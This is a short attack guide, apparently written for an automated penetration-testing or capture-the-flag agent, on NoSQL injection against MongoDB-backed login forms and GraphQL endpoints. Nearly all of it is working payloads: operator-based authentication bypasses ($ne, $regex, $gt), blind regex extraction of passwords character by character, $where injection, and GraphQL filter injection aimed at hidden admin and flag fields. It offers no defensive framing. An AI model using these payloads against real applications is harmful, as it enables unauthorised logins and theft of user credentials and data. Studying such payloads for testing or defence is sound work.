# Attack Guide: NoSQL Injection
Tags: nosqli, nosql injection, mongodb injection, operator injection

## Strategy
1. Find a login form or search/filter endpoint.
2. NoSQLi works by injecting MongoDB query operators into JSON parameters.
3. ALWAYS set json_body:true when testing NoSQLi — operators need JSON structure.
4. The most common bypass: replace password string with an operator object.
5. With form encoding: use array syntax - password[$ne]=anything.

## Authentication Bypass Payloads
All require json_body:true:
- Basic: {"username": "admin", "password": {"$ne": ""}}
- Regex: {"username": "admin", "password": {"$regex": ".*"}}
- GT: {"username": "admin", "password": {"$gt": ""}}
- Login as any user: {"username": {"$ne": ""}, "password": {"$ne": ""}}
- Specific user regex: {"username": {"$regex": "^admin"}, "password": {"$ne": ""}}

## Data Extraction (Blind NoSQLi)
- Regex character extraction: {"username": "admin", "password": {"$regex": "^a"}}
  Test each starting character, then extend: ^ab, ^ac, etc.
- $where injection: {"$where": "this.username == 'admin' && this.password.match(/^a/)"}

## GraphQL + NoSQLi Combo
1. First run GraphQL introspection to find the schema.
2. If a query takes filter arguments, inject operators via json_body:true:
   {"query": "{ users(filter: {role: {$ne: \"user\"}}) { username email flag } }"}
3. Try querying for hidden users: {"query": "{ users(admin: true) { username flag } }"}
4. Look for flag, secret, admin fields in the schema types.

## Payloads (Form-encoded fallback)
- Form bypass: username=admin&password[$ne]=x
- Where injection: {"$where": "this.username == 'admin'"}
